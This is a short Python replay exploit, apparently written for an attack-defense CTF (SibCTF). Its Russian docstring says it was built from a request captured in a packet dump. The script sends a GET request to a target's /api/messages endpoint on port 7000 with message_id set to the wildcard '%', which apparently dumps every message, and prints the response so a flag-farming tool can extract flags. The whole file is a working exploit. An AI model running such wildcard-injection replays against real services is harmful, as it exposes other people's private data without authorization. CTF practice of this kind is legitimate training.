#!/usr/bin/env python3
"""
Replay-сплойт по перехваченному из team1.pcap запросу:
  GET /api/messages?message_id=%25 HTTP/1.1 (порт 7000, SMP)
Фарма передаёт IP цели (10.60.2.10) в sys.argv[1] и сама парсит SibCTF{...} из stdout.
"""
import sys
import requests

target = sys.argv[1]
r = requests.get(f"http://{target}:7000/api/messages", params={"message_id": "%"}, timeout=6)
print(r.text)
